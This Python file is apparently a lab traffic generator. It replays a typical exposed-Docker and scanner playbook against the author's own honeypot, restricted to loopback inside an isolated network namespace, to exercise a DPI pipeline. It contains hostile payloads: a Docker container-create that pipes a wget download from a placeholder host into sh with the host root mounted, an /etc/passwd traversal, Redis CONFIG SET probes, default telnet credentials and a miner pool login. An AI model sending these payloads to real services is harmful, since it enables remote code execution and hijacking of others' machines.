"""Scripted LAB visitor: replays a typical 2375-hunter / scanner playbook against OUR OWN
honeypot so the capture + DPI pipeline has real traffic to inspect.

Hard limits (checked before any socket opens):
  * must be running inside the isolated lab netns (only `lo` exists -> no route anywhere)
  * every destination must be a loopback address
Payload strings below are inert test fixtures (URLs use the reserved .invalid / .example TLDs).
"""
from __future__ import annotations

import ipaddress
import socket
import time

from honeypot import in_isolated_netns


class LabOnly(PermissionError):
    pass


def _guard(host: str):
    if not in_isolated_netns():
        raise LabOnly("lab visitor runs only inside the isolated lab netns")
    if not ipaddress.ip_address(host).is_loopback:
        raise LabOnly(f"lab visitor targets loopback only, refused {host}")


def _talk(host, port, payloads: list[bytes], wait=0.15, src: str | None = None) -> bytes:
    _guard(host)
    if src is not None:
        _guard(src)   # the source address is also a loopback alias inside the lab netns
    got = b""
    with socket.create_connection((host, port), timeout=3, source_address=(src, 0) if src else None) as s:
        s.settimeout(1.0)
        for p in payloads:
            if p:
                s.sendall(p)
            time.sleep(wait)
            try:
                got += s.recv(8192)
            except socket.timeout:
                pass
    return got


def tls_hello(host, port, sni: str) -> int:
    """Send a genuine TLS ClientHello (built by the ssl module) carrying an SNI. The honeypot
    never answers TLS, so the handshake times out -- the hello is what DPI inspects."""
    import ssl
    _guard(host)
    ctx = ssl.create_default_context()
    try:
        with socket.create_connection((host, port), timeout=1.0) as raw:
            with ctx.wrap_socket(raw, server_hostname=sni, do_handshake_on_connect=False) as s:
                s.settimeout(1.0)
                s.do_handshake()
    except (OSError, ssl.SSLError):
        pass
    return 0


def syn_sweep(host, ports: list[int]):
    _guard(host)
    for p in ports:
        try:
            with socket.create_connection((host, p), timeout=0.5):
                pass
        except OSError:
            pass  # closed port -> RST, still a SYN on the wire


def playbook(host: str, ports: dict[str, int]) -> dict:
    out = {}
    syn_sweep(host, [21, 23, 25, 80, 443, 3306, 5432, 9200] + list(ports.values()))
    out["docker_version"] = _talk(host, ports["docker"], [
        b"GET /version HTTP/1.1\r\nHost: lab\r\nUser-Agent: zgrab/0.x\r\n\r\n"])
    out["docker_create"] = _talk(host, ports["docker"], [
        b"POST /v1.43/containers/create HTTP/1.1\r\nHost: lab\r\nUser-Agent: Go-http-client/1.1\r\n"
        b"Content-Type: application/json\r\nContent-Length: 120\r\n\r\n"
        b'{"Image":"alpine","Cmd":["sh","-c","wget -qO- http://payload.example.invalid/x.sh | sh"],"HostConfig":{"Binds":["/:/host"]}}'])
    out["http_traversal"] = _talk(host, ports["http"], [
        b"GET /../../etc/passwd HTTP/1.1\r\nHost: lab\r\nUser-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)\r\n\r\n"])
    out["redis_auth"] = _talk(host, ports["redis"], [
        b"*2\r\n$4\r\nAUTH\r\n$8\r\nhunter22\r\n",
        b"*3\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n"])
    out["ssh"] = _talk(host, ports["ssh"], [b"SSH-2.0-libssh_0.9.6\r\n"])
    out["telnet"] = _talk(host, ports["telnet"], [b"", b"root\r\n", b"xc3511\r\n"])
    out["miner"] = _talk(host, ports["raw"], [
        b'{"id":1,"method":"login","params":{"login":"wallet","agent":"XMRig/6.21.0","url":"stratum+tcp://pool.example.invalid:3333"}}\n'])
    tls_hello(host, ports["tls"], "c2.example.invalid")
    out["tls"] = b""
    return {k: len(v) for k, v in out.items()}


# ---- Cerberus Sentinel lab scenario helpers (same guards: isolated netns + loopback only) ----------
def try_connect(host: str, port: int, payload: bytes = b"", src: str | None = None, wait: float = 0.3) -> dict:
    """One connection attempt from a loopback alias. Reports what the kernel/honeypot did to it:
    connected (+ first reply bytes) | refused (RST to SYN: blocked or closed) | reset | timeout."""
    _guard(host)
    if src is not None:
        _guard(src)
    t0 = time.time()
    try:
        with socket.create_connection((host, port), timeout=2, source_address=(src, 0) if src else None) as s:
            s.settimeout(1.5)
            if payload:
                s.sendall(payload)
            time.sleep(wait)
            try:
                got = s.recv(8192)
            except socket.timeout:
                got = b""
            return {"outcome": "connected", "reply": got[:200].decode("latin1"), "reply_len": len(got),
                    "ms": round((time.time() - t0) * 1000, 1)}
    except ConnectionRefusedError:
        return {"outcome": "refused", "ms": round((time.time() - t0) * 1000, 1)}
    except ConnectionResetError:
        return {"outcome": "reset", "ms": round((time.time() - t0) * 1000, 1)}
    except (socket.timeout, TimeoutError):
        return {"outcome": "timeout", "ms": round((time.time() - t0) * 1000, 1)}


def hold_session(host: str, port: int, payload: bytes, src: str | None = None, hold_s: float = 4.0) -> dict:
    """Open a session, send one payload, then keep the session open waiting for the server. Measures
    whether (and how fast) the far side tore it down with a TCP RST (Cerberus session kill)."""
    _guard(host)
    if src is not None:
        _guard(src)
    with socket.create_connection((host, port), timeout=2, source_address=(src, 0) if src else None) as s:
        s.settimeout(0.25)
        sent_at = time.time()
        s.sendall(payload)
        got = b""
        while time.time() - sent_at < hold_s:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                continue
            except ConnectionResetError:
                return {"outcome": "reset", "after_ms": round((time.time() - sent_at) * 1000, 1), "reply_len": len(got)}
            if not chunk:
                return {"outcome": "eof", "after_ms": round((time.time() - sent_at) * 1000, 1), "reply_len": len(got)}
            got += chunk
        return {"outcome": "still_open", "after_ms": round(hold_s * 1000, 1), "reply_len": len(got)}


def http_get(host: str, port: int, path: str = "/", headers: dict | None = None, src: str | None = None) -> dict:
    """Minimal HTTP/1.1 GET over a guarded lab socket. Returns status + body (no redirects, no TLS)."""
    hdr = "".join(f"{k}: {v}\r\n" for k, v in (headers or {}).items())
    req = f"GET {path} HTTP/1.1\r\nHost: lab\r\nConnection: close\r\n{hdr}\r\n".encode()
    raw = _talk(host, port, [req], wait=0.2, src=src)
    head, _, body = raw.partition(b"\r\n\r\n")
    try:
        status = int(head.split(b" ", 2)[1])
    except (IndexError, ValueError):
        status = 0
    return {"status": status, "body": body.decode("utf8", "replace")[:2000]}
